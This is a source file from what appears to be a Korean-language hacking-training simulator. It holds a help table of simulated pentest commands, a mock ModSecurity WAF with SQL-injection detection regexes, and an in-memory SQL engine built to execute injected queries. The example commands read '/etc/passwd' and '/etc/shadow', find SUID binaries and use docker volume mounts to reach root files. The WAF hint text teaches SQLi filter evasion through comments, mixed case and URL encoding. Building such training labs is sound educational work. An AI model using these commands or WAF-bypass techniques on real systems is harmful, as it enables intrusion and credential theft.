  msfconsole:'msfconsole\n  Metasploit Framework 콘솔\n  (훈련 환경에서는 개별 도구 직접 사용)',
  ls:       'ls [-la] [경로]\n  파일/디렉터리 목록\n  -l     상세 정보\n  -a     숨김 파일 포함\n  예: ls -la /home',
  cat:      'cat <파일>\n  파일 내용 출력\n  예: cat /etc/passwd',
  cd:       'cd <경로>\n  디렉터리 이동\n  예: cd /home/user',
  grep:     'grep <패턴> <파일>\n  파일에서 문자열 검색\n  예: grep password config.txt',
  find:     'find <경로> [-name <패턴>] [-perm <권한>]\n  파일 검색\n  -perm -4000    SUID 파일 찾기\n  -perm -002     쓰기 가능 파일 찾기\n  예: find / -perm -4000',
  su:       'su <사용자>\n  사용자 전환\n  예: su admin',
  sudo:     'sudo [-l] <명령>\n  -l     허용된 명령 목록\n  예: sudo -l\n      sudo cat /root/flag.txt',
  chmod:    'chmod <모드> <파일>\n  파일 권한 변경\n  예: chmod +x script.sh',
  docker:   'docker <명령>\n  ps              컨테이너 목록\n  images          이미지 목록\n  run -v          볼륨 마운트 실행\n  예: docker run -v /root:/mnt alpine cat /mnt/flag.txt',
  mysql:    'mysql -u <user> -p<비밀번호>\n  MySQL 클라이언트 접속\n  예: mysql -u root -pMySecretPw',
  tar:      'tar -xvf <파일>\n  아카이브 추출\n  예: tar -xvf exploit.tar',
  gunzip:   'gunzip <파일.gz>\n  gzip 압축 해제\n  예: gunzip exploit.tar.gz',
  mv:       'mv <원본> <대상>\n  파일/디렉터리 이동·이름 변경\n  예: mv su.so.2.1011x su.so.2',
  rm:       'rm [-r] <파일|디렉터리>\n  파일 삭제 (-r: 디렉터리 재귀 삭제)\n  예: rm -r temp/',
  touch:    'touch <파일>\n  빈 파일 생성\n  예: touch notes.txt',
  mkdir:    'mkdir <디렉터리>\n  디렉터리 생성\n  예: mkdir /tmp/work',
  stat:     'stat <파일>\n  파일 상태 정보 (권한·소유자·크기)\n  예: stat /etc/shadow',
  file:     'file <파일>\n  파일 유형 판별\n  예: file /usr/bin/viewer',
  strings:  'strings <파일>\n  바이너리에서 문자열 추출\n  예: strings /usr/bin/app',
  base64:   'base64 <파일>\n  파일을 Base64로 인코딩\n  예: base64 /etc/shadow',
  getfacl:  'getfacl <파일>\n  파일 ACL(접근 제어 목록) 조회\n  예: getfacl /etc/passwd',
  crontab:  'crontab -l\n  현재 사용자의 cron 작업 목록\n  예: crontab -l',
  ps:       'ps [aux]\n  실행 중인 프로세스 목록\n  예: ps aux',
  netstat:  'netstat\n  네트워크 연결 상태 (ss 별칭)\n  예: netstat',
  ss:       'ss\n  네트워크 소켓 상태\n  예: ss',
  linpeas:  'linpeas\n  Linux 권한 상승 자동 스캐너\n  SUID·cron·docker·설정파일 등 자동 탐색',
  linenum:  'linenum\n  Linux 열거 자동 스캐너\n  시스템 정보·사용자·권한 자동 수집',
  viewer:   'viewer <파일>\n  SUID 뷰어 — root 권한으로 파일 읽기\n  예: viewer /root/flag.txt',
  burpsuite:'burpsuite\n  BurpSuite HTTP 프록시 시작\n  브라우저와 서버 사이에서 HTTP 요청을 가로채고 수정\n  예: burpsuite',
  intercept:'intercept <on|off>\n  BurpSuite Intercept 토글\n  on:  요청 가로채기 활성화\n  off: 요청 가로채기 비활성화\n  예: intercept on',
  cookie:   'cookie <show|set <key>=<value>>\n  쿠키 조회 및 변조\n  show               현재 쿠키 표시\n  set <key>=<value>  쿠키 값 변조\n  예: cookie show\n      cookie set role=admin',
  forward:  'forward\n  가로챈 요청을 (변조된 쿠키와 함께) 서버로 전달\n  예: forward',
  zap:      'zap\n  OWASP ZAP 웹 취약점 스캐너 GUI 열기\n  Quick Start에서 URL을 입력하고 Attack 버튼으로 자동 스캔\n  예: zap',
  'jwt-crack':'jwt-crack <토큰>\n  JWT 시크릿 키 브루트포스\n  HS256 서명 키를 딕셔너리 공격으로 복구\n  예: jwt-crack eyJhbGciOiJIUzI1NiJ9...',
  'jwt_tool': 'jwt_tool <토큰>\n  JWT 분석·변조 도구 (jwt-crack 별칭)\n  예: jwt_tool eyJhbGciOiJIUzI1NiJ9...',
  getcap:    'getcap [-r] <경로>\n  파일의 Linux Capabilities 조회\n  -r     재귀 검색\n  예: getcap -r /\n      getcap /usr/bin/python3',
  openssl:   'openssl passwd [-1] [-salt <솔트>] <비밀번호>\n  비밀번호 해시 생성 (MD5-crypt 등)\n  -1       MD5 해시 알고리즘\n  -salt    솔트 값 지정\n  예: openssl passwd -1 -salt xyz pass123',
  uname:     'uname [-a|-r]\n  시스템/커널 정보 출력\n  -a     전체 시스템 정보\n  -r     커널 버전만 출력\n  예: uname -r',
};
// ── 하드 모드 WAF(ModSecurity): naive SQLi 시그니처를 차단, 난독화(주석/대소문자/인코딩)로만 우회 ──
function wafActive() { return M && M.diff && M.diff.key === 'hard' && ['sqli_login', 'sqli_union', 'blind_sqli'].includes(M.attackPath); }
function wafEvaded(s) {
  if (/\/\*.*?\*\//.test(s)) return true;                 // 인라인 주석
  if (/%[0-9a-f]{2}/i.test(s)) return true;               // URL 인코딩
  const kw = s.match(/union|select|or|and|sleep|substring|substr|mid|ascii/gi) || [];
  if (kw.some(k => k !== k.toLowerCase() && k !== k.toUpperCase())) return true; // 대소문자 변형
  return false;
}
function wafBlocked(s) {
  if (!wafActive() || !s) return false;
  if (wafEvaded(s)) return false;
  return /union\s+(all\s+)?select/i.test(s) || /\bor\b\s+\d+\s*=\s*\d+/i.test(s) || /'\s*or\s+/i.test(s) || /\band\b\s+(ascii|substring|substr|mid|length|char_length)\s*\(/i.test(s) || /\bsleep\s*\(/i.test(s);
}
function wafDeny() {
  bumpNoise(5); // WAF에 차단된 공격 시도 = 로그에 남는 시끄러운 흔적
  tprint(`HTTP/1.1 403 Forbidden\nContent-Type: text/html\nServer: Apache/2.4.52 (Ubuntu)\n\n<html><head><title>403 Forbidden</title></head><body>\n<h1>Access Denied</h1>\n<p>ModSecurity: Access denied with code 403 (phase 2).\nMatched rule 942100 (SQL Injection Attack Detected via libinjection).</p>\n</body></html>` + edu("\n\n💡 WAF(ModSecurity)가 공격 시그니처를 차단했어요.\n   난독화로 우회하세요: 인라인 주석 UN/**/ION SE/**/LECT, 대소문자 UnIoN sElEcT, URL 인코딩 %55NION."), 'w');
}
/* ═══ 미니 SQL 엔진 — 주입된 쿼리를 정규식이 아니라 실제로 파싱·실행 (교육용 서브셋) ═══ */
function sqlErr(near) { const e = new Error('sql'); e.sqlNear = (near || '').slice(0, 32); return e; }
function sqlTokenize(s) {
  const toks = []; let i = 0;
  while (i < s.length) {
    const c = s[i];
    if (/\s/.test(c)) { i++; continue; }
    if (c === '-' && s[i + 1] === '-') { while (i < s.length && s[i] !== '\n') i++; continue; }
    if (c === '#') { while (i < s.length && s[i] !== '\n') i++; continue; }
    if (c === "'" || c === '"') {
      const q = c; let j = i + 1, str = '';
      while (j < s.length) {
        if (s[j] === '\\' && j + 1 < s.length) { str += s[j + 1]; j += 2; continue; }
        if (s[j] === q) { if (s[j + 1] === q) { str += q; j += 2; continue; } break; }
        str += s[j]; j++;
      }
      if (j >= s.length || s[j] !== q) throw sqlErr(s.slice(i));
      toks.push({ t: 'str', v: str }); i = j + 1; continue;
    }
    if (c === '0' && (s[i + 1] === 'x' || s[i + 1] === 'X')) { let j = i + 2; while (j < s.length && /[0-9a-f]/i.test(s[j])) j++; const hx = s.slice(i + 2, j); let str = ''; for (let k = 0; k + 1 < hx.length; k += 2) str += String.fromCharCode(parseInt(hx.substr(k, 2), 16) || 0); toks.push({ t: 'str', v: str, hex: true }); i = j; continue; } // MySQL 16진 리터럴은 문자열 컨텍스트에서 바이트 문자열(0x7e='~')
    if (/[0-9]/.test(c) || (c === '.' && /[0-9]/.test(s[i + 1]))) { let j = i; while (j < s.length && /[0-9.]/.test(s[j])) j++; toks.push({ t: 'num', v: parseFloat(s.slice(i, j)) }); i = j; continue; }
    if (c === '@' && s[i + 1] === '@') { let j = i + 2; while (j < s.length && /[a-z_]/i.test(s[j])) j++; toks.push({ t: 'at', v: s.slice(i, j).toLowerCase() }); i = j; continue; }
    if (/[a-z_]/i.test(c)) { let j = i; while (j < s.length && /[a-z0-9_]/i.test(s[j])) j++; toks.push({ t: 'id', v: s.slice(i, j) }); i = j; continue; }
    const two = s.substr(i, 2);
    if (two === '<=' || two === '>=' || two === '<>' || two === '!=') { toks.push({ t: 'op', v: two }); i += 2; continue; }
    if (c === '=' || c === '<' || c === '>') { toks.push({ t: 'op', v: c }); i++; continue; }
    if ('(),*.;'.includes(c)) { toks.push({ t: 'punc', v: c }); i++; continue; }
    throw sqlErr(s.slice(i));
  }
  return toks;
}
function SqlParser(toks) { this.toks = toks; this.i = 0; }
SqlParser.prototype.peek = function () { return this.toks[this.i]; };
SqlParser.prototype.next = function () { return this.toks[this.i++]; };
SqlParser.prototype.isKw = function (w) { const t = this.peek(); return t && t.t === 'id' && t.v.toLowerCase() === w; };
SqlParser.prototype.eatKw = function (w) { if (this.isKw(w)) { this.i++; return true; } return false; };
SqlParser.prototype.expectPunc = function (p) { const t = this.next(); if (!t || t.t !== 'punc' || t.v !== p) throw sqlErr(t ? String(t.v) : 'EOF'); };
SqlParser.prototype.parseSelect = function () {
  if (!this.eatKw('select')) throw sqlErr(this.peek() ? String(this.peek().v) : 'EOF');
  const cols = [];
  do { if (this.peek() && this.peek().t === 'punc' && this.peek().v === '*') { this.i++; cols.push({ kind: 'star' }); } else cols.push(this.parseExpr()); }
  while (this.peek() && this.peek().t === 'punc' && this.peek().v === ',' && (this.i++, true));
  let from = null, where = null, orderBy = null, limit = null;
  if (this.eatKw('from')) { const t = this.next(); if (!t || t.t !== 'id') throw sqlErr(t ? String(t.v) : 'EOF'); from = t.v.toLowerCase(); }
  if (this.eatKw('where')) where = this.parseExpr();
  if (this.isKw('order')) { this.i++; if (!this.eatKw('by')) throw sqlErr('order'); const t = this.next(); if (!t || t.t !== 'num') throw sqlErr(t ? String(t.v) : 'EOF'); orderBy = t.v; }
  if (this.eatKw('limit')) { const a = this.next(); if (!a || a.t !== 'num') throw sqlErr('limit'); if (this.peek() && this.peek().t === 'punc' && this.peek().v === ',') { this.i++; const b = this.next(); limit = { off: a.v, cnt: b ? b.v : 0 }; } else limit = { off: 0, cnt: a.v }; }
  let node = { kind: 'select', cols, from, where, orderBy, limit };
  if (this.eatKw('union')) { this.eatKw('all'); node = { kind: 'union', left: node, right: this.parseSelect() }; }
  return node;
};
// 구문 디스패치: SELECT / INSERT / UPDATE (스택 쿼리·2차 주입용 DML)
SqlParser.prototype.parseStmt = function () {
  if (this.isKw('insert')) return this.parseInsert();
  if (this.isKw('update')) return this.parseUpdate();
  return this.parseSelect();
};
SqlParser.prototype.parseInsert = function () {
  this.eatKw('insert'); if (!this.eatKw('into')) throw sqlErr('into');
  const t = this.next(); if (!t || t.t !== 'id') throw sqlErr(t ? String(t.v) : 'EOF'); const table = t.v.toLowerCase();
  let cols = null;
  if (this.peek() && this.peek().t === 'punc' && this.peek().v === '(') {
    this.i++; cols = [];
    do { const c = this.next(); if (!c || c.t !== 'id') throw sqlErr(c ? String(c.v) : 'EOF'); cols.push(c.v.toLowerCase()); }
    while (this.peek() && this.peek().t === 'punc' && this.peek().v === ',' && (this.i++, true));
    this.expectPunc(')');
  }
  if (!this.eatKw('values')) throw sqlErr('values');
  this.expectPunc('('); const vals = [];
  do { vals.push(this.parseExpr()); } while (this.peek() && this.peek().t === 'punc' && this.peek().v === ',' && (this.i++, true));
  this.expectPunc(')');
  return { kind: 'insert', table, cols, vals };
};
SqlParser.prototype.parseUpdate = function () {
  this.eatKw('update');
  const t = this.next(); if (!t || t.t !== 'id') throw sqlErr(t ? String(t.v) : 'EOF'); const table = t.v.toLowerCase();
  if (!this.eatKw('set')) throw sqlErr('set');
  const sets = [];
  do { const c = this.next(); if (!c || c.t !== 'id') throw sqlErr(c ? String(c.v) : 'EOF'); const col = c.v.toLowerCase(); const op = this.next(); if (!op || op.t !== 'op' || op.v !== '=') throw sqlErr(op ? String(op.v) : 'EOF'); sets.push({ col, val: this.parseExpr() }); }
  while (this.peek() && this.peek().t === 'punc' && this.peek().v === ',' && (this.i++, true));
  let where = null; if (this.eatKw('where')) where = this.parseExpr();
  return { kind: 'update', table, sets, where };
};
SqlParser.prototype.parseExpr = function () { return this.parseOr(); };
SqlParser.prototype.parseOr = function () { let l = this.parseAnd(); while (this.isKw('or')) { this.i++; l = { kind: 'or', l, r: this.parseAnd() }; } return l; };
SqlParser.prototype.parseAnd = function () { let l = this.parseNot(); while (this.isKw('and')) { this.i++; l = { kind: 'and', l, r: this.parseNot() }; } return l; };
SqlParser.prototype.parseNot = function () { if (this.isKw('not')) { this.i++; return { kind: 'not', e: this.parseNot() }; } return this.parseCmp(); };
SqlParser.prototype.parseCmp = function () {
  const l = this.parsePrimary(); const t = this.peek();
  if (t && t.t === 'op') { this.i++; return { kind: 'cmp', op: t.v, l, r: this.parsePrimary() }; }
  if (this.isKw('like')) { this.i++; return { kind: 'like', l, r: this.parsePrimary() }; }
  if (this.isKw('is')) { this.i++; const neg = this.eatKw('not'); this.eatKw('null'); return { kind: 'isnull', l, neg }; }
  return l;
};
SqlParser.prototype.parsePrimary = function () {
  const t = this.peek(); if (!t) throw sqlErr('EOF');
  if (t.t === 'num') { this.i++; return { kind: 'num', v: t.v }; }
  if (t.t === 'str') { this.i++; return { kind: 'str', v: t.v }; }
  if (t.t === 'at') { this.i++; return { kind: 'at', v: t.v }; }
  if (t.t === 'punc' && t.v === '(') {
    this.i++;
    if (this.isKw('select')) { const sub = this.parseSelect(); this.expectPunc(')'); return { kind: 'subq', q: sub }; }
    const e = this.parseExpr(); this.expectPunc(')'); return e;
  }
  if (t.t === 'punc' && t.v === '*') { this.i++; return { kind: 'star' }; }
  if (t.t === 'id') {
    const low0 = t.v.toLowerCase();
    // CASE WHEN cond THEN val [WHEN …] [ELSE val] END
    if (low0 === 'case') {
      this.i++;
      const whens = [];
      while (this.isKw('when')) { this.i++; const c = this.parseExpr(); if (!this.eatKw('then')) throw sqlErr('then'); whens.push({ c, v: this.parseExpr() }); }
      if (!whens.length) throw sqlErr('case');
      let els = null; if (this.eatKw('else')) els = this.parseExpr();
      if (!this.eatKw('end')) throw sqlErr('end');
      return { kind: 'case', whens, els };
    }
    this.i++;
    if (this.peek() && this.peek().t === 'punc' && this.peek().v === '(') {
      this.i++;
      // CAST(expr AS type) / CONVERT(expr, type) — type spec skipped
      if (low0 === 'cast') {
        const e = this.parseExpr(); this.eatKw('as');
        let ty = ''; if (this.peek() && this.peek().t === 'id') ty = this.peek().v.toLowerCase();
        let g = 0;
        while (this.peek() && !(this.peek().t === 'punc' && this.peek().v === ')' && g === 0)) { const pk = this.peek(); if (pk.t === 'punc' && pk.v === '(') g++; else if (pk.t === 'punc' && pk.v === ')') g--; this.i++; }
        this.expectPunc(')'); return { kind: 'func', name: 'cast', args: [e], castType: ty };
      }
      const args = [];
      if (!(this.peek() && this.peek().t === 'punc' && this.peek().v === ')')) {
        do { if (this.peek() && this.peek().t === 'punc' && this.peek().v === '*') { this.i++; args.push({ kind: 'star' }); } else args.push(this.parseExpr()); }
        while (this.peek() && this.peek().t === 'punc' && this.peek().v === ',' && (this.i++, true));
      }
      let sep = null;
      if (low0 === 'group_concat' && this.isKw('separator')) { this.i++; sep = this.parseExpr(); }
      this.expectPunc(')'); return { kind: 'func', name: low0, args, sep };
    }
    let name = t.v;
    if (this.peek() && this.peek().t === 'punc' && this.peek().v === '.') { this.i++; const c2 = this.next(); name = (c2 && c2.v) || name; }
    const low = name.toLowerCase();
    if (low === 'null') return { kind: 'null' };
    if (low === 'true') return { kind: 'num', v: 1 };
    if (low === 'false') return { kind: 'num', v: 0 };
    return { kind: 'col', name: low };
  }
  throw sqlErr(String(t.v));
};
function sqlToNum(v) { if (typeof v === 'number') return v; if (v == null) return 0; const n = parseFloat(v); return isNaN(n) ? 0 : n; }
function sqlLooksNum(v) { return typeof v === 'number' || (typeof v === 'string' && v !== '' && !isNaN(Number(v))); }
function sqlTruthy(v) { if (v == null) return false; return sqlToNum(v) !== 0; }
function sqlCmp(a, op, b) {
  let r;
  if (sqlLooksNum(a) && sqlLooksNum(b)) { const x = sqlToNum(a), y = sqlToNum(b); r = op === '=' ? x === y : op === '<' ? x < y : op === '>' ? x > y : op === '<=' ? x <= y : op === '>=' ? x >= y : x !== y; }
  else { const x = String(a), y = String(b); r = op === '=' ? x === y : op === '<' ? x < y : op === '>' ? x > y : op === '<=' ? x <= y : op === '>=' ? x >= y : x !== y; }
  return r ? 1 : 0;
}
function sqlEvalExpr(node, row, ctx) {
  switch (node.kind) {
    case 'num': return node.v;
    case 'str': return node.v;
    case 'null': return null;
    case 'at': switch (node.v) { case '@@version': return ctx.db.version; case '@@version_comment': return 'MySQL Community Server (GPL)'; case '@@datadir': return '/var/lib/mysql/'; case '@@hostname': return ctx.db.host || 'db01'; default: return ''; }
    case 'col': { if (row && node.name in row) return row[node.name]; throw sqlErr(node.name); }
    case 'or': return (sqlTruthy(sqlEvalExpr(node.l, row, ctx)) || sqlTruthy(sqlEvalExpr(node.r, row, ctx))) ? 1 : 0;
    case 'and': return (sqlTruthy(sqlEvalExpr(node.l, row, ctx)) && sqlTruthy(sqlEvalExpr(node.r, row, ctx))) ? 1 : 0;
    case 'not': return sqlTruthy(sqlEvalExpr(node.e, row, ctx)) ? 0 : 1;
    case 'cmp': return sqlCmp(sqlEvalExpr(node.l, row, ctx), node.op, sqlEvalExpr(node.r, row, ctx));
    case 'like': { const s = String(sqlEvalExpr(node.l, row, ctx)); const pat = String(sqlEvalExpr(node.r, row, ctx)); const re = new RegExp('^' + pat.replace(/[.*+?^${}()|[\]\\]/g, '\\$&').replace(/%/g, '.*').replace(/_/g, '.') + '$'); return re.test(s) ? 1 : 0; }
    case 'isnull': { const v = sqlEvalExpr(node.l, row, ctx); const n = v == null; return (node.neg ? !n : n) ? 1 : 0; }
    case 'subq': { const r = sqlEvalSelect(node.q, ctx); if (!r.rows.length) return null; return r.rows[0][r.columns[0]]; }
    case 'case': { for (const w of node.whens) if (sqlTruthy(sqlEvalExpr(w.c, row, ctx))) return sqlEvalExpr(w.v, row, ctx); return node.els != null ? sqlEvalExpr(node.els, row, ctx) : null; }
    case 'star': return 1;
    case 'func': return sqlFunc(node, row, ctx);
    default: throw sqlErr(node.kind);
  }
}
function sqlFunc(node, row, ctx) {
  const a = node.args, ev = n => sqlEvalExpr(n, row, ctx);
  switch (node.name) {
    case 'ascii': case 'ord': { const s = String(ev(a[0]) == null ? '' : ev(a[0])); return s.length ? s.charCodeAt(0) : 0; }
    case 'char': return String.fromCharCode(sqlToNum(ev(a[0])));
    case 'substring': case 'substr': case 'mid': { const s = String(ev(a[0]) == null ? '' : ev(a[0])); const pos = sqlToNum(ev(a[1])); const len = a[2] != null ? sqlToNum(ev(a[2])) : s.length; return s.substr(pos - 1, len); }
    case 'length': case 'char_length': case 'len': { const v = ev(a[0]); return v == null ? 0 : String(v).length; }
    case 'concat': return a.map(x => { const v = ev(x); return v == null ? '' : String(v); }).join('');
    case 'database': case 'schema': return ctx.db.name;
    case 'version': return ctx.db.version;
    case 'user': case 'current_user': case 'system_user': return 'app@localhost';
    case 'if': return sqlTruthy(ev(a[0])) ? ev(a[1]) : ev(a[2]);
    case 'ifnull': { const v = ev(a[0]); return v == null ? (a[1] != null ? ev(a[1]) : null) : v; }
    case 'coalesce': { for (const x of a) { const v = ev(x); if (v != null) return v; } return null; }
    case 'nullif': { const x = ev(a[0]), y = ev(a[1]); return (x === y || String(x) === String(y)) ? null : x; }
    case 'hex': { const v = ev(a[0]); const s = v == null ? '' : String(v); let h = ''; for (let i = 0; i < s.length; i++) h += s.charCodeAt(i).toString(16).toUpperCase().padStart(2, '0'); return h; }
    case 'unhex': { const s = String(ev(a[0]) == null ? '' : ev(a[0])); let o = ''; for (let i = 0; i + 1 < s.length; i += 2) o += String.fromCharCode(parseInt(s.substr(i, 2), 16) || 0); return o; }
    case 'lower': case 'lcase': return String(ev(a[0]) == null ? '' : ev(a[0])).toLowerCase();
    case 'upper': case 'ucase': return String(ev(a[0]) == null ? '' : ev(a[0])).toUpperCase();
    case 'left': { const s = String(ev(a[0]) == null ? '' : ev(a[0])); return s.slice(0, Math.max(0, sqlToNum(ev(a[1])))); }
    case 'right': { const s = String(ev(a[0]) == null ? '' : ev(a[0])); const n = Math.max(0, sqlToNum(ev(a[1]))); return n ? s.slice(-n) : ''; }
    case 'floor': return Math.floor(sqlToNum(ev(a[0])));
    case 'round': { const n = a[1] != null ? sqlToNum(ev(a[1])) : 0; const f = Math.pow(10, n); return Math.round(sqlToNum(ev(a[0])) * f) / f; }
    case 'rand': { if (ctx._rseed == null) ctx._rseed = ((a[0] != null ? sqlToNum(ev(a[0])) : 12345) >>> 0) || 1; ctx._rseed = (Math.imul(ctx._rseed, 1103515245) + 12345) >>> 0; return (ctx._rseed % 100000) / 100000; }
    case 'cast': case 'convert': { const v = ev(a[0]); const ty = (node.castType || '').toLowerCase(); if (/int|signed|unsigned|dec|numeric|float|double/.test(ty)) return sqlToNum(v); return v == null ? null : String(v); }
    case 'current_database': case 'current_schema': return ctx.db.name;
    case 'pg_sleep': { const n = Math.min(4, Math.max(0, sqlToNum(ev(a[0])))); ctx.delay = Math.max(ctx.delay, n); return 0; }
    case 'sleep': { const n = Math.min(4, Math.max(0, sqlToNum(ev(a[0])))); ctx.delay = Math.max(ctx.delay, n); return 0; }
    case 'benchmark': { ctx.delay = Math.max(ctx.delay, 2); return 0; }
    // 집계: 현재 결과 집합(ctx._aggRows) 전체에 대해 평가
    case 'count': { const rows = ctx._aggRows || (row ? [row] : []); if (!a.length || (a[0] && a[0].kind === 'star')) return rows.length; return rows.filter(r => sqlEvalExpr(a[0], r, ctx) != null).length; }
    case 'group_concat': { const rows = ctx._aggRows || (row ? [row] : []); let sep = ','; if (node.sep != null) { const sv = sqlEvalExpr(node.sep, row, ctx); sep = sv == null ? '' : String(sv); } return rows.map(r => a.map(x => { const v = sqlEvalExpr(x, r, ctx); return v == null ? '' : String(v); }).join('')).join(sep); }
    // 에러 기반 추출 오라클: 2번째 인자의 문자열을 XPATH 오류로 누출 (MySQL extractvalue/updatexml)
    case 'extractvalue': { const leak = String(ev(a[1]) == null ? '' : ev(a[1])).slice(0, 32); const e = sqlErr(leak); e.xpath = leak; throw e; }
    case 'updatexml': { const leak = String(ev(a[1]) == null ? '' : ev(a[1])).slice(0, 32); const e = sqlErr(leak); e.xpath = leak; throw e; }
    default: throw sqlErr(node.name + '()');
  }
}
function sqlEvalSelect(node, ctx) {
  if (ctx.depth > 8) throw sqlErr('nested too deep');
  ctx.depth++;
  try {
    if (node.kind === 'union') {
      const L = sqlEvalSelect(node.left, ctx), R = sqlEvalSelect(node.right, ctx);
      if (L.columns.length !== R.columns.length) { const e = sqlErr('union'); e.unionMismatch = true; throw e; }
      return { columns: L.columns, rows: L.rows.concat(R.rows.map(r => { const o = {}; L.columns.forEach((c, k) => o[c] = r[R.columns[k]]); return o; })) };
    }
    let table = node.from ? ctx.db.tables[node.from] : null;
    if (node.from && !table) { const e = sqlErr(node.from); e.noTable = node.from; throw e; }
    let base = table ? table.slice() : [{}];
    // 에러 기반 함수(extractvalue/updatexml)는 MySQL에서 행 매칭 여부와 무관하게 항상 오류를 던진다.
    // WHERE의 AND 단락 평가로 가려지지 않도록, 필터 전에 한 번 강제 평가해 누출 오류를 일으킨다.
    if (node.where) sqlForceErrFns(node.where, base[0] || {}, ctx);
    if (node.where) base = base.filter(r => sqlTruthy(sqlEvalExpr(node.where, r, ctx)));
    if (node.orderBy != null) { const n = node.orderBy; if (n < 1 || n > node.cols.length) { const e = sqlErr('order'); e.badOrder = n; throw e; } }
    if (node.limit) base = base.slice(node.limit.off, node.limit.off + node.limit.cnt);
    const columns = [], colNodes = [];
    node.cols.forEach((cexpr, idx) => {
      if (cexpr.kind === 'star') { const names = table && table[0] ? Object.keys(table[0]) : (base[0] ? Object.keys(base[0]) : []); names.forEach(nm => { columns.push(nm); colNodes.push({ kind: 'col', name: nm }); }); }
      else { columns.push(sqlColLabel(cexpr, idx)); colNodes.push(cexpr); }
    });
    // 집계 함수(count·group_concat)가 있으면 집합 전체를 한 행으로 접는다
    if (colNodes.some(sqlHasAgg)) {
      const prev = ctx._aggRows; ctx._aggRows = base;
      const o = {}; colNodes.forEach((cn, k) => { o[columns[k]] = sqlEvalExpr(cn, base[0] || {}, ctx); });
      ctx._aggRows = prev;
      return { columns, rows: [o] };
    }
    const rows = base.map(r => { const o = {}; colNodes.forEach((cn, k) => { o[columns[k]] = sqlEvalExpr(cn, r, ctx); }); return o; });
    return { columns, rows };
  } finally { ctx.depth--; }
}
function sqlHasAgg(node) {
  if (!node || typeof node !== 'object') return false;
  if (node.kind === 'func' && (node.name === 'count' || node.name === 'group_concat')) return true;
  if (node.kind === 'case') { if (node.whens && node.whens.some(w => sqlHasAgg(w.c) || sqlHasAgg(w.v))) return true; return !!(node.els && sqlHasAgg(node.els)); }
  if (node.l && sqlHasAgg(node.l)) return true; if (node.r && sqlHasAgg(node.r)) return true; if (node.e && sqlHasAgg(node.e)) return true;
  if (node.args && node.args.some(sqlHasAgg)) return true;
  return false;
}
// WHERE에 있는 에러 기반 함수(extractvalue/updatexml)를 찾아 한 번 평가 → 항상 오류를 던지게 한다(실제 MySQL과 동일).
function sqlForceErrFns(node, row, ctx) {
  if (!node || typeof node !== 'object') return;
  if (node.kind === 'func' && (node.name === 'extractvalue' || node.name === 'updatexml')) { sqlEvalExpr(node, row, ctx); return; }
  if (node.kind === 'case') { if (node.whens) node.whens.forEach(w => { sqlForceErrFns(w.c, row, ctx); sqlForceErrFns(w.v, row, ctx); }); sqlForceErrFns(node.els, row, ctx); return; }
  sqlForceErrFns(node.l, row, ctx); sqlForceErrFns(node.r, row, ctx); sqlForceErrFns(node.e, row, ctx);
  if (node.args) node.args.forEach(a => sqlForceErrFns(a, row, ctx));
}
// 스택 쿼리 DML: 인메모리 시뮬 테이블을 변경 (2차/저장형 주입용). 쓰기 횟수·행 수 상한.
function sqlExecDml(node, ctx) {
  const table = ctx.db.tables[node.table];
  if (!table) { const e = sqlErr(node.table); e.noTable = node.table; throw e; }
  if ((ctx.writes || 0) > 500) throw sqlErr('too many writes');
  if (node.kind === 'insert') {
    const cols = node.cols || (table[0] ? Object.keys(table[0]) : []);
    if (!cols.length || node.vals.length !== cols.length) throw sqlErr('column count');
    if (table.length >= 500) throw sqlErr('table full');
    const r = {}; cols.forEach((c, k) => { r[c] = sqlEvalExpr(node.vals[k], {}, ctx); }); table.push(r); ctx.writes = (ctx.writes || 0) + 1;
    return { dml: 'insert', affected: 1, columns: [], rows: [] };
  }
  let aff = 0;
  for (const r of table) { if (!node.where || sqlTruthy(sqlEvalExpr(node.where, r, ctx))) { for (const s of node.sets) r[s.col] = sqlEvalExpr(s.val, r, ctx); aff++; ctx.writes = (ctx.writes || 0) + 1; if ((ctx.writes || 0) > 500) break; } }
  return { dml: 'update', affected: aff, columns: [], rows: [] };
}
function sqlColLabel(cexpr, idx) { if (cexpr.kind === 'col') return cexpr.name; if (cexpr.kind === 'at') return cexpr.v; return 'c' + (idx + 1); }
function sqlSplitStmts(toks) { const out = [[]]; for (const t of toks) { if (t.t === 'punc' && t.v === ';') out.push([]); else out[out.length - 1].push(t); } return out.filter(a => a.length); }
// 메인 엔트리: 여러 ;-구분 구문 실행 → {results:[{columns,rows}|{error,...}], delay}
function sqlRun(db, sql) {
  const ctx = { db, delay: 0, depth: 0, writes: 0 }; const results = [];
  let stmts;
  try { stmts = sqlSplitStmts(sqlTokenize(sql)); }
  catch (e) { return { results: [{ error: 'syntax', near: e.sqlNear || '' }], delay: 0 }; }
  for (const toks of stmts) {
    if (!toks.length) continue;
    try {
      const p = new SqlParser(toks); const ast = p.parseStmt(); if (p.peek()) throw sqlErr(String(p.peek().v));
      results.push((ast.kind === 'insert' || ast.kind === 'update') ? sqlExecDml(ast, ctx) : sqlEvalSelect(ast, ctx));
    }
    catch (e) { results.push({ error: e.xpath != null ? 'extractvalue' : e.unionMismatch ? 'union' : e.badOrder ? 'order' : e.noTable ? 'notable' : 'syntax', near: e.sqlNear || '', xpath: e.xpath, badOrder: e.badOrder, noTable: e.noTable }); }
  }
  if (!results.length) results.push({ error: 'syntax', near: '' });
  return { results, delay: ctx.delay };
}
// 시나리오 데이터로 인메모리 DB 구성
function sqlDb() {
  const d = M.blindSqliData || M.sqliData || {};
  const users = (d.users || []).map(u => ({ id: u.id, username: u.username, password: u.password, email: u.email }));
  const gallery = [
    { id: 1, title: '사내 야유회', image: 'derpy.png' },
    { id: 2, title: '제품 소개', image: 'cat.png' },
    { id: 3, title: '브랜드 로고', image: 'flag.png' },
  ];
  return { name: d.dbName || 'app_db', version: d.dbVersion || '5.7.42-0ubuntu0.18.04.1', host: d.dbHost || 'db01', tables: { users, gallery } };
}
// 미션 수명 동안 유지되는 DB 핸들 — 스택 쿼리 쓰기(2차/저장형 주입)가 다음 요청에도 반영되도록
function sqlDbLive() { if (!M._sqlDb) M._sqlDb = sqlDb(); return M._sqlDb; }
// sqlmap --passwords: DB 서버 계정(mysql.user) 해시 + 사전 공격 결과(시뮬레이션). 시드로 결정적.
// 약한 비번만 평문이 "크랙"되고(= 시드된 값 노출), 강한 계정(debian-sys-maint)은 미해독으로 남는다. 실제 크래킹 없음.
function sqlmapDbAccounts(seed) {
  const r = seedRng('sqlmapdb:' + String(seed || 'DB'));
  const hex = n => { let s = ''; for (let i = 0; i < n; i++) s += '0123456789ABCDEF'[Math.floor(r() * 16)]; return s; };
